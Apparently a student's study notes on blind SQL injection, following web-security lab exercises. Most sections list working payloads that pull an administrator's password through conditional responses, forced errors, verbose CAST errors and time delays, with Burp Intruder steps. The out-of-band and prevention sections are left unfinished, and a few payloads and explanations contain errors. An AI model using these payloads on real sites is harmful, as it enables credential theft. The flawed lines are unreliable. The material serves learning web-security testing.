# BLIND SQL Injection

Q. What is blind SQL injection?

A. This happens when a website is vulnerable to SQL injection but its HTTP response doesnt contain the results to the relevant SQL query
Many techniques such as UNION attacks are not effective with blind SQL injection vulnerabilities. This is because they rely on being able to see(as per the name BLIND) the results of the injected query within the application's responses

## Exploiting blind SQL injection by triggering conditional responses

- xyz' AND (SELECT SUBSTRING(Password,1,1) FROM Users WHERE Username = 'Administrator') > 'm

This returns "Welcome Back" message showing that the first character of the password is greater than the letter 'm'

- xyz' AND (SELECT SUBSTRING(Password,1,1) FROM Users WHERE Username = 'Administrator') = 't

This does not return "Welcome Back" message showing that the first character of the password is less than the letter 't'
Then you send that request to INTERCEPT from REPEATER and set the values to launch the attack(Cluster Attack) 

## Exploiting blind SQL injection by triggering conditional errors

- xyz' || (SELECT CASE WHEN (1=1) THEN TO_CHAR(1/0) ELSE '' END) ||'

Condition: 1=1 (true) → Executes THEN 1/0.
Result: Division by zero (1/0) forces a database error.
Behavior: The page crashes or shows an error (e.g., HTTP 500).

- xyz' || (SELECT CASE WHEN LENGTH(password)=20 THEN TO_CHAR(1/0) ELSE '' END FROM users WHERE username='administrator') ||'

Condition: 1=1 (true) → Executes THEN 1/0.
Result: Division by zero (1/0) forces a database error, meaning the passwords length 20(depending)
Behavior: The page crashes or shows an error (e.g., HTTP 500).

- xyz' || (SELECT CASE WHERE SUBSTR(password,1,1)='a' THEN TO_CHAR(1/0) ELSE '' FROM users WHERE username='administrator') ||'

Run this in the INTRUDER to change the password character to therefore crak the password.

## Extracting sensitive data via verbose SQL error messages

'AND CAST((SELECT 1) as int) = 1--     -->      Meaning is 1=1 so no error

'AND CAST((SELECT username FROM users LIMIT 1) as int) = 1--  -->  Gives us the error telling the first username in the list which is the administrator and as administrator is in the first row of usernames than its password should be in the corresponding column of it therefore, 

'AND CAST((SELECT password FROM users LIMIT 1) as int) = 1--  -->  this than gives us the password of the first user(administrator) in the form of an error

## Exploiting blind SQL injection by triggering time delays

- Oracle       dbms_pipe.receive_message(('a'),10)
- Microsoft	   WAITFOR DELAY '0:0:10'
- PostgreSQL   SELECT pg_sleep(10)
- MySQL	       SELECT SLEEP(10)

Simple payload injection BUT with proper syntax like if tracking id is xyz soooo
xyz' || (PAYLOAD)--   -->  should be according to this systax and proper DBMS of the 4 listed above else wont work


## Blind SQL injection with time delays and information retrieval

' || (SELECT CASE WHEN (1=1)THEN pg_sleep(5) ELSE pg_sleep(-1) END)--  -->  This tels us that true and false statement can be used

' || (SELECT CASE WHEN (username='administrator')THEN pg_sleep(5) ELSE pg_sleep(-1) END FROM users)--  --> This tells us,
1. users table exists or not
2. is there a username named administrator

' || (SELECT CASE WHEN (username='administrator' AND LENGTH(password)=20)THEN pg_sleep(5) ELSE pg_sleep(-1) END FROM users)--
- This tell us the length of the password

' || (SELECT CASE WHEN (username='administrator' AND SUBSTRING(password,1,1) = 'a')THEN pg_sleep(5) ELSE pg_sleep(-1) END FROM users)--
- This tell us the password itself from INTRUDER

## Exploiting blind SQL injection using out-of-band (OAST) techniques

IF none of the techniques described so far work. The application's response doesn't depend on the query returning any data, a database error occurring, or on the time taken to execute the query.
In this situation, it is often possible to exploit the blind SQL injection vulnerability by triggering out-of-band network interactions to a system that you control.

                                              NAI CHAL RAHA 'BURP SUITE COLLABORATOR' ;)

## How to prevent blind SQL injection attacks?

                                              NAI CHAL RAHA 'BURP SUITE COLLABORATOR' ;)


